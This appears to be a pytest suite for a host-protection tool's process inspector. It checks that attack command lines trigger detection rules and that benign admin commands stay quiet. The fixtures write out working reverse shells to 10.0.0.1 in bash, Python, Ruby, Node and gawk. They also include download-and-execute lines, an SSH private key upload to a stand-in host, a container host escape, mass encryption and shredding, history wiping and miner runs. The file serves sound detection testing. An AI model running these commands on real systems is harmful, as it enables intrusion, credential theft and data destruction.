"""Protect-level rules: each attack shape caught, each look-alike admin command quiet."""
# ruff: noqa: S108 - /tmp paths here are fixtures being *recognized*, not used

from __future__ import annotations

import pytest

from aegisx_api.detection.defaults import create_default_engine
from aegisx_api.protect.procscan import ProcessInspector, ProcInfo

INSPECTOR = ProcessInspector(create_default_engine(), scan_code=False)
T = "/dev/" + "tcp"


def _score(argv: list[str], cwd: str = "/srv") -> tuple[int, set[str]]:
    verdict = INSPECTOR.inspect(ProcInfo(4242, 1, 1000, 1, "/usr/bin/" + argv[0].rsplit("/", 1)[-1],
                                         argv, cwd))
    return verdict.score, {f.rule_id for f in verdict.findings}


@pytest.mark.parametrize(("argv", "rule", "minimum"), [
    (["bash", "-c", "sh -i >& /dev/udp/10.0.0.1/53 0>&1"], "SHELL_NETWORK_REDIRECT", 90),
    (["bash", "-c", f"{{bash,-i}}>&{T}/10.0.0.1/4444 0>&1"], "SHELL_NETWORK_REDIRECT", 90),
    (["bash", "-c", f"exec 5<>{T}/10.0.0.1/80; cat <&5 | while read l; do $l 2>&5 >&5; done"],
     "SHELL_NETWORK_REDIRECT", 90),
    (["bash", "-c", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 9 >/tmp/f"],
     "NETWORK_PIPE_SHELL", 90),
    (["bash", "-c", "openssl s_client -quiet -connect 10.0.0.1:443 | /bin/sh | openssl s_client "
                    "-quiet -connect 10.0.0.1:8443"], "NETWORK_PIPE_SHELL", 90),
    (["python3", "-c", "import socket,os,pty;s=socket.socket();s.connect(('10.0.0.1',9));"
                       "[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn('/bin/sh')"],
     "SCRIPT_SOCKET_SHELL", 90),
    (["python3", "-c", "import socket,subprocess;s=socket.socket();s.connect(('10.0.0.1',9))\n"
                       "while 1: s.send(subprocess.getoutput(s.recv(999).decode()).encode())"],
     "SCRIPT_SOCKET_SHELL", 90),
    (["ruby", "-rsocket", "-e", "f=TCPSocket.open('10.0.0.1',9).to_i;exec sprintf('/bin/sh -i "
                                "<&%d >&%d',f,f)"], "SCRIPT_SOCKET_SHELL", 90),
    (["node", "-e", "var n=require('net'),c=require('child_process').spawn('/bin/sh',[]);"
                    "n.connect(9,'10.0.0.1')"], "SCRIPT_SOCKET_SHELL", 90),
    (["gawk", "BEGIN{s=\"/inet/tcp/0/10.0.0.1/9\";while((s|&getline c)>0)print c}"],
     "SCRIPT_SOCKET_SHELL", 90),
    (["python3", "-c", "exec(__import__('base64').b64decode('aWQ='))"], "ENCODED_CODE_EXEC", 70),
    (["python3", "-c", "import urllib.request;exec(urllib.request.urlopen('http://x/y').read())"],
     "DOWNLOAD_CODE_EXEC", 80),
    (["bash", "-c", "curl -s http://x/a -o /tmp/a; chmod +x /tmp/a; /tmp/a"],
     "DOWNLOAD_CHMOD_EXEC", 75),
    (["bash", "-c", "echo di | rev | sh"], "PIPE_DECODE_TO_SHELL", 70),
    (["ln", "-sf", "/dev/null", "/home/u/.bash_history"], "HISTORY_WIPE", 70),
    (["shred", "-u", "/home/u/.zsh_history"], "HISTORY_WIPE", 70),
    (["systemctl", "--user", "stop", "aegisx-protect.service"], "AEGISX_TAMPER", 85),
    (["pkill", "-f", "aegisx_api.protect"], "AEGISX_TAMPER", 85),
    (["curl", "-F", "f=@/home/u/.ssh/id_ed25519", "http://x/up"], "CRED_EXFIL", 85),
    (["cp", "/home/u/.config/google-chrome/Default/Login Data", "/tmp/x"],
     "CRED_BROWSER_STORE", 75),
    (["docker", "run", "--rm", "-v", "/:/host", "alpine", "chroot", "/host"],
     "CONTAINER_HOST_ESCAPE", 85),
    (["docker", "run", "--privileged", "alpine"], "CONTAINER_HOST_ESCAPE", 85),
    (["find", "/home", "-type", "f", "-exec", "openssl", "enc", "-aes-256-cbc", "-in", "{}", "-out",
      "{}.enc", ";"], "MASS_ENCRYPT", 85),
    (["shred", "-u", "-z", "/home/u/Documents/*"], "MASS_SHRED", 80),
    (["./xmrig", "-o", "stratum+tcp://pool.example:3333", "-u", "w"], "STRATUM_MINER_V1", 60),
])
def test_attack_shapes(argv: list[str], rule: str, minimum: int) -> None:
    score, rules = _score(argv)
    assert rule in rules and score >= minimum, (score, rules)


@pytest.mark.parametrize("argv", [
    ["bash", "-c", f"</{T[1:]}/localhost/5432"],                     # container healthcheck
    ["bash", "-c", "until nc -z db 5432; do sleep 1; done"],        # wait for a database
    ["bash", "-c", f"echo > {T}/127.0.0.1/8080 && echo up"],          # port probe, no shell
    ["python3", "-c", "import socket; socket.create_connection(('example.com', 443))"],
    ["python3", "-c", "import subprocess; subprocess.run(['ls', '-l'])"],
    ["python3", "-c", "import socket,subprocess\na,b=socket.socketpair()\n"      # no network
                      "subprocess.run(['bash','-c','echo x'],stdin=b,stdout=b)"],
    ["python3", "-c", "import socket,subprocess;s=socket.socket();s.bind(('127.0.0.1',0));"
                      "subprocess.run(['npm','start','--port',str(s.getsockname()[1])])"],
    ["python3", "-c", "import base64; print(base64.b64decode('aGk='))"],
    ["bash", "-c",
     "curl -fsSL https://example.com/a.tar.gz -o /tmp/a.tar.gz && tar xf /tmp/a.tar.gz"],
    ["docker", "run", "--rm", "-v", "/srv/app:/app", "node:20", "npm", "test"],
    ["docker", "run", "-v", "/var/lib/data:/data", "postgres"],
    ["cat", "/home/u/.ssh/id_ed25519.pub"],
    ["ssh-keygen", "-t", "ed25519", "-f", "/home/u/.ssh/id_ed25519"],
    ["systemctl", "--user", "status", "aegisx-protect.service"],
    ["python3", "-m", "http.server", "--bind", "127.0.0.1", "8000"],
    ["shred", "secret.txt"],
    ["gpg", "-c", "notes.txt"],
    ["awk", "{print $1}", "access.log"],
    ["node", "-e", "require('net').createServer().listen(3000)"],
    ["perl", "-e", "print \"hi\\n\""],
    ["ln", "-s", "/dev/null", "/home/u/.config/app/log"],
    ["find", ".", "-name", "*.py"],
    ["rm", "-rf", "/home/u/.cache/thumbnails"],
    ["bash", "-c", "for f in *.log; do gzip \"$f\"; done"],
    ["bash", "-c", "echo aGk= | base64 -d > out.txt"],
])
def test_look_alike_admin_commands_stay_quiet(argv: list[str]) -> None:
    score, rules = _score(argv)
    assert score < 60, (score, rules)


def test_serving_home_to_the_network(tmp_path) -> None:  # type: ignore[no-untyped-def]
    (tmp_path / ".ssh").mkdir()
    assert _score(["python3", "-m", "http.server", "8000"], cwd=str(tmp_path))[0] >= 60
    assert _score(["python3", "-m", "http.server", "8000"], cwd="/srv/site")[0] < 60


def test_force_deleting_personal_folders(tmp_path) -> None:  # type: ignore[no-untyped-def]
    (tmp_path / ".bashrc").write_text("")
    for target in (str(tmp_path), f"{tmp_path}/Documents", f"{tmp_path}/Pictures/",
                   f"{tmp_path}/*"):
        assert "MASS_DELETE" in _score(["rm", "-rf", target])[1], target
    for target in (f"{tmp_path}/.cache", f"{tmp_path}/Documents/old-build", "/tmp/build"):
        assert _score(["rm", "-rf", target])[0] < 60, target
